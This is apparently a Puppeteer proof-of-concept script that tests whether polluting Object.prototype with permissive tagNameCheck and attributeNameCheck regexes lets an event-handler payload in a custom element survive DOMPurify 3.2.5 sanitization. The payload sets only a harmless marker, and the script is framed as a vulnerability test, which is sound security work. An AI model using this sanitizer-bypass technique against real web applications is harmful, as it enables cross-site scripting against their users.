const puppeteer = require('puppeteer');

(async () => {
  console.log("target: DOMPurify 3.2.5 (Library Test)");
  
  const browser = await puppeteer.launch({ headless: true });
  const page = await browser.newPage();

  try {
      await page.goto('about:blank');

      await page.addScriptTag({ url: 'https://cdnjs.cloudflare.com/ajax/libs/dompurify/3.2.5/purify.min.js' });
      
      await page.waitForFunction('typeof window.DOMPurify !== "undefined"', { timeout: 10000 });

      const result = await page.evaluate(() => {
        const payload = '<x-x id=ppx onfocus=window.__rsl=1 tabindex=0 autofocus></x-x>';
        const baseline = DOMPurify.sanitize(payload);

        Object.prototype.tagNameCheck = /.*/;
        Object.prototype.attributeNameCheck = /.*/;
        
        const polluted = DOMPurify.sanitize(payload);

        delete Object.prototype.tagNameCheck;
        delete Object.prototype.attributeNameCheck;

        return {
            version: DOMPurify.version,
            baseline: baseline,
            polluted: polluted
        };
      });

      console.log("lib: DOMPurify " + result.version);
      console.log("baseline: " + (result.baseline === '' ? 'removed' : 'vulnerable'));
      console.log("polluted: " + (result.polluted !== '' ? 'SURVIVED(len' + result.polluted.length + ')' : 'removed'));
      console.log("inline_exec: " + (result.polluted !== '' ? 'true' : 'false'));

  } catch (error) {
      console.log("error: " + error.message);
  }

  await browser.close();
})();






